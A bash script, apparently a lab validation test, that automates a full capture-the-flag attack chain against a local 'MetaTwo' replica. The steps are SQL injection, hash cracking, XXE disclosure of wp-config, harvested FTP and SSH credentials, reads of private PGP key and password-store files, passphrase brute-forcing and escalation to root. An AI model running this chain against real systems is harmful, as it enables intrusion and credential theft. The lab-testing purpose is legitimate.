#!/usr/bin/env bash
# Player-side MetaTwo chain: SQLi -> PHPass recovery -> WordPress media
# upload/XXE -> FTP config -> mailer credential -> SSH -> PGP recovery -> root.
set -euo pipefail

host="${METATWO_TEST_HOST:-127.0.0.1}"
http_port="${METATWO_HTTP_PORT:-18080}"
ftp_port="${METATWO_FTP_PORT:-10021}"
ssh_port="${METATWO_SSH_PORT:-10022}"
base="http://${host}:${http_port}"
tmp="$(mktemp -d)"
stage="initialization"
trap 'rc=$?; if [ "$rc" -ne 0 ]; then printf "EXTERNAL CHAIN FAILED at stage: %s (exit %s)\n" "$stage" "$rc" >&2; fi; rm -rf "$tmp"' EXIT

for tool in curl sshpass gpg python3; do
  command -v "$tool" >/dev/null || { echo "Missing client tool: $tool" >&2; exit 1; }
done

stage="public business"
curl --fail --silent --show-error --max-time 15 "$base/" > "$tmp/home.html"
grep -Fq 'MetaPress' "$tmp/home.html"
curl --fail --silent --show-error --max-time 15 "$base/events/" > "$tmp/events.html"
grep -Fqi 'bookingpress' "$tmp/events.html"
grep -Fq 'Startup meeting' "$tmp/events.html"

stage="public BookingPress appointment submission"
METATWO_TEST_HOST="$host" METATWO_HTTP_PORT="$http_port" \
  python3 "$(dirname "$0")/appointment-submit.py"

curl --fail --silent --show-error --max-time 15 "$base/wp-login.php" > "$tmp/login.html"
grep -Fq 'user_login' "$tmp/login.html"

stage="BookingPress SQLi and manager password recovery"
export METATWO_TEST_HOST="$host" METATWO_HTTP_PORT="$http_port"
python3 "$(dirname "$0")/booking-ajax.py"
python3 "$(dirname "$0")/phpass-crack.py"
manager_password="$(cat /tmp/metatwo-manager-password)"
[ -n "$manager_password" ] || { echo 'Manager password recovery produced no value' >&2; exit 1; }

stage="restricted WordPress manager login"
curl --fail --silent --show-error --max-time 20 \
  --cookie-jar "$tmp/wp-cookies" --cookie "$tmp/wp-cookies" \
  --data-urlencode 'log=manager' \
  --data-urlencode "pwd=${manager_password}" \
  --data-urlencode 'wp-submit=Log In' \
  --data-urlencode "redirect_to=$base/wp-admin/profile.php" \
  --data-urlencode 'testcookie=1' \
  "$base/wp-login.php" -o "$tmp/login-response.html"
curl --fail --silent --show-error --max-time 20 -L \
  --cookie "$tmp/wp-cookies" "$base/wp-admin/profile.php" > "$tmp/profile.html"
grep -Fq 'profile-page' "$tmp/profile.html"
! grep -Fq 'id="loginform"' "$tmp/profile.html"
echo "PASS: manager password recovered from SQLi hash and authenticated"

stage="normal WAV media upload"
python3 "$(dirname "$0")/wp-wav-upload.py"

stage="WAV/iXML XXE wp-config disclosure"
python3 "$(dirname "$0")/xxe-media.py"
config="/tmp/metatwo-wp-config.php"
test -s "$config"
ftp_user="$(sed -n "s/^[[:space:]]*define( 'FTP_USER', '\([^']*\)' );/\1/p" "$config" | head -n 1)"
ftp_password="$(sed -n "s/^[[:space:]]*define( 'FTP_PASS', '\([^']*\)' );/\1/p" "$config" | head -n 1)"
ftp_host="$(sed -n "s/^[[:space:]]*define( 'FTP_HOST', '\([^']*\)' );/\1/p" "$config" | head -n 1)"
[ "$ftp_user" = "metapress.htb" ] && [ "$ftp_host" = "ftp.metapress.htb" ] && [ -n "$ftp_password" ] || {
  echo "XXE-recovered FTP configuration is incomplete" >&2; exit 1;
}

stage="FTP mailer retrieval"
curl --fail --silent --show-error --max-time 20 \
  --ftp-skip-pasv-ip --user "${ftp_user}:${ftp_password}" \
  "ftp://${host}:${ftp_port}/mailer/send_email.php" > "$tmp/mailer.php"
grep -Fq 'jnelson@metapress.htb' "$tmp/mailer.php"
curl --fail --silent --show-error --max-time 15 --ftp-skip-pasv-ip \
  --user "${ftp_user}:${ftp_password}" "ftp://${host}:${ftp_port}/mailer/PHPMailer/VERSION" > "$tmp/phpmailer-version.txt"
grep -Fxq '6.6.3' "$tmp/phpmailer-version.txt"
mailer_password="$(grep -F '$mail->Password = "' "$tmp/mailer.php" | head -n 1 | cut -d '"' -f 2)"
[ -n "$mailer_password" ] || { echo 'Mailer did not disclose the SSH credential' >&2; exit 1; }

stage="SSH and user Flag"
SSHPASS="$mailer_password" sshpass -e ssh -p "$ssh_port" \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  -o ConnectTimeout=10 "jnelson@${host}" 'id -un' > "$tmp/ssh-user.txt"
grep -Fxq 'jnelson' "$tmp/ssh-user.txt"
SSHPASS="$mailer_password" sshpass -e ssh -p "$ssh_port" \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  -o ConnectTimeout=10 "jnelson@${host}" "cat /home/jnelson/user.txt" > "$tmp/user-flag.txt"
grep -Eq '^TTP[{][a-z2-7]{16}[}]$' "$tmp/user-flag.txt"

stage="Passpie PGP private-key recovery"
SSHPASS="$mailer_password" sshpass -e ssh -p "$ssh_port" \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  -o ConnectTimeout=10 "jnelson@${host}" "cat /home/jnelson/.passpie/.keys" > "$tmp/passpie.keys"
SSHPASS="$mailer_password" sshpass -e ssh -p "$ssh_port" \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  -o ConnectTimeout=10 "jnelson@${host}" "cat /home/jnelson/.passpie/ssh/root.pass" > "$tmp/root.pass"
mkdir -m 0700 "$tmp/gnupg"
if ! gpg --batch --homedir "$tmp/gnupg" --import "$tmp/passpie.keys" >"$tmp/gpg-import.log" 2>&1; then
  echo "GPG private-key import failed:" >&2
  sed -n '1,20p' "$tmp/gpg-import.log" >&2
  exit 1
fi
echo "Passpie key armor blocks:"
grep -E '^-----BEGIN PGP' "$tmp/passpie.keys" || true
echo "Imported GPG secret-key records:"
gpg --batch --homedir "$tmp/gnupg" --list-secret-keys --with-colons | awk -F: '$1 == "sec" {print "sec keyid=" $5 " created=" $6}'
sed -n '/-----BEGIN PGP MESSAGE-----/,/-----END PGP MESSAGE-----/p' "$tmp/root.pass" \
  | sed -e 's/^.*\(-----BEGIN PGP MESSAGE-----\)/\1/' \
        -e 's/^[[:space:]]*//' \
        -e 's/\(-----END PGP MESSAGE-----\).*$/\1/' > "$tmp/root.pass.pgp"
grep -Fq -- '-----BEGIN PGP MESSAGE-----' "$tmp/root.pass.pgp"
# Do not run --list-packets in the populated keyring: GnuPG may attempt
# secret-key decryption and trigger pinentry before the candidate loop.
passpie_password=""
while IFS= read -r candidate; do
  if gpg --batch --yes --homedir "$tmp/gnupg" --pinentry-mode loopback \
      --passphrase "$candidate" --output "$tmp/root.pass.clear" \
      --decrypt "$tmp/root.pass.pgp" >"$tmp/gpg-decrypt.log" 2>&1; then
    passpie_password="$candidate"
    break
  else
    echo "GPG candidate rejected (length=${#candidate}); diagnostic:"
    sed -n '1,8p' "$tmp/gpg-decrypt.log"
  fi
done < "$(dirname "$0")/fixtures/passpie-candidates.txt"
[ -n "$passpie_password" ] || { echo 'Passpie PGP private-key passphrase was not recovered' >&2; exit 1; }

stage="Passpie root credential export"
root_password="$(SSHPASS="$mailer_password" sshpass -e ssh -p "$ssh_port" \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  -o ConnectTimeout=10 "jnelson@${host}" \
  "passpie --database=/home/jnelson/.passpie copy root@ssh --passphrase='${passpie_password}' --to=stdout" | tr -d '\r')"
[ -n "$root_password" ] || { echo 'Passpie did not export root@ssh password' >&2; exit 1; }

stage="su root and Root Flag"
METATWO_SSH_RECOVERED_PASSWORD="$mailer_password" \
METATWO_ROOT_PASSWORD="$root_password" \
  python3 "$(dirname "$0")/verify-root-su.py"

echo 'EXTERNAL PLAYER CHAIN PASSED: SQLi -> manager PHPass -> media upload -> WAV/iXML XXE -> wp-config FTP credentials -> mailer -> SSH -> Passpie PGP crack -> su root'
